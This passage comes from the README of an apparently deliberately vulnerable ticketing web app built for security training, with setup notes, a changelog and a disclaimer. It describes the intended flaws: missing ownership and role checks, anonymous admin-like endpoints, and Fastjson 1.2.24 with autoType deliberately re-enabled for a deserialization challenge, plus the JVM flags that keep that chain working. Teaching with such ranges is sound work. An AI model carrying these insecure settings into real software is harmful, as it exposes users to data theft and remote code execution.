1. **注册页为占位实现**：`register.html` 调用 `PUT /api/user/profile`（需登录），页面注册实际不可用；后端已提供 `POST /api/user/register`（需手机验证码），可直接通过接口注册。
2. **物流标识区分**：`orders.logistics_id` 关联 `logistics.id`（物流内部主键，整数），`orders.waybill_no` 与 `logistics.waybill_no` 为对外运单号（如 `ZT870442606952`）。物流详情接口 `/api/logistics/{logisticsId}` 按内部主键查询；订单详情同时返回内部主键与运单号，前端用内部主键请求物流详情，运单号仅作展示，不再以订单号或运单号直接查询物流。
3. **接口鉴权口径**：`/api/ticket/list`、`/api/ticket/comments/**`、`/api/verify-code/view`、`/api/system/init-db` 等为匿名可访问；其余 `/api/**` 均需登录，但多数未做角色与对象归属校验（即上述漏洞来源）。
4. **依赖与版本**：Fastjson 1.2.24、Spring Boot 2.7.18 均为演示选型，不具备生产安全性。**运行环境固定为 JDK 11**：Fastjson 1.2.24 的 autoType 利用链需要反射访问 `com.sun.rowset` 等 JDK 内部包，JDK 17/21 的模块系统默认禁止该访问，挑战 23 会以 `InaccessibleObjectException` 失败；如确需在 17/21 上运行，须追加 JVM 参数 `--add-opens java.sql.rowset/com.sun.rowset=ALL-UNNAMED --add-opens java.sql.rowset/javax.sql.rowset=ALL-UNNAMED`，但这不是推荐做法。
5. **编译期语言级别**：工程源码按 Java 8 兼容语法编写（未使用 `String.isBlank()` 等 9+ 新 API），但 `pom.xml` 的 `java.version` 为 11，请在 IDEA 中把 Project SDK / Module SDK / Language Level 统一设为 11，避免出现"找不到符号"类编译错误。
6. **存量数据**：`init.sql` 的图片地址已改为相对路径，但已初始化过的数据库仍需重新执行 `/api/system/init-db`（或在 `ticket` 表中手工更新 `image_url`）后生效。

---

## 十一、变更记录

- **2026-12-08**：新增 `selfcheck.py` 全关卡自检脚本（挑战 1~23，一键判定并自动重置数据），README 增加使用说明。
- **2026-12-08**：测试账号 `user2` 密码统一为 `123456`（与 `user1` 及 100 个测试用户一致），`challenge.html` 账号表与文档同步更新。
- **2026-12-07**：运行环境固定为 **JDK 11**。`pom.xml` 中 Fastjson 由 `1.2.83` 降至 `1.2.24`，恢复 autoType 默认开启状态用于挑战 23；同时把源码中的 `String.isBlank()`（Java 11 API）改为 `trim().isEmpty()`，避免 IDE 语言级别为 8 时编译报"找不到符号"。
- **2026-12-04**：页脚"初始化数据库"右侧新增"下载靶场最新代码"外链（`https://github.com/goldroad/jumai`，新标签页打开）。
- **2026-12-04**：`/api/system/init-db` 浏览器直接访问时返回初始化结果页，5 秒后自动返回首页（含手动返回链接）；AJAX 携带 `satoken` 调用仍返回纯文本提示。
- **2026-12-04**：个人中心"我的订单"下方新增"秒杀订单"菜单，展示本人秒杀记录；新增查询接口 `GET /api/ticket/seckill/my`（按当前登录用户过滤，关联演出名称、秒杀价、演出时间与封面）。
- **2026-12-04**：秒杀入口调整至商品详情页（专区列表仅"查看详情"）；新增 `seckill_record` 表，同一用户对同一秒杀票限购一次（唯一键兜底）；永彬Ryan.B 特惠票库存设为 1，用于演示超卖。
- **2026-12-04**：新增秒杀专区。导航栏"演出分类"右侧加入"秒杀专区"入口（`/seckill.html`）；`ticket` 表新增 `is_seckill`、`seckill_start`、`seckill_end` 字段，初始化脚本生成 4 个秒杀商品，开始时间为初始化时刻、24 小时内结束；商品列表接口支持 `seckill=1` 筛选，专区按钮调用 `POST /api/ticket/seckill/{id}`。
- **2026-12-03**：重构物流标识关联。`orders.logistics_id` 改为关联 `logistics.id` 的内部主键（BIGINT），新增 `waybill_no` 存放对外运单号；`logistics` 表补充 `waybill_no` 字段；个人中心改用物流内部主键请求物流详情，运单号仅作展示，修复此前订单号 / 运单号 / 物流主键混用导致的链路错位。
- **2026-11-30**：统一短信验证码接口。个人中心发送验证码由 `/api/sms/send` 改为 `/api/verify-code/send`，换绑手机号校验由 `/api/sms/verify` 改为新增的 `/api/verify-code/check`；所有发送验证码的调用统一改为表单（`application/x-www-form-urlencoded`）提交，与后端 `@RequestParam` 对齐。
- **2026-11-30**：修复种子商品图片。`init.sql` 中 `image_url` 由 `http://localhost:8080/images/*.jpg` 改为站内相对路径（`/uploads/banner.jpg`、`/uploads/*_default.jpg`），不再依赖 8080 端口或不存在的 `images` 目录。

---

## 十二、免责声明

本项目仅用于安全教学、漏洞原理演示与授权测试环境搭建。请勿将其部署于互联网、用于未授权的渗透测试，或承载任何真实用户数据与交易。因不当使用造成的一切后果由使用者自行承担。
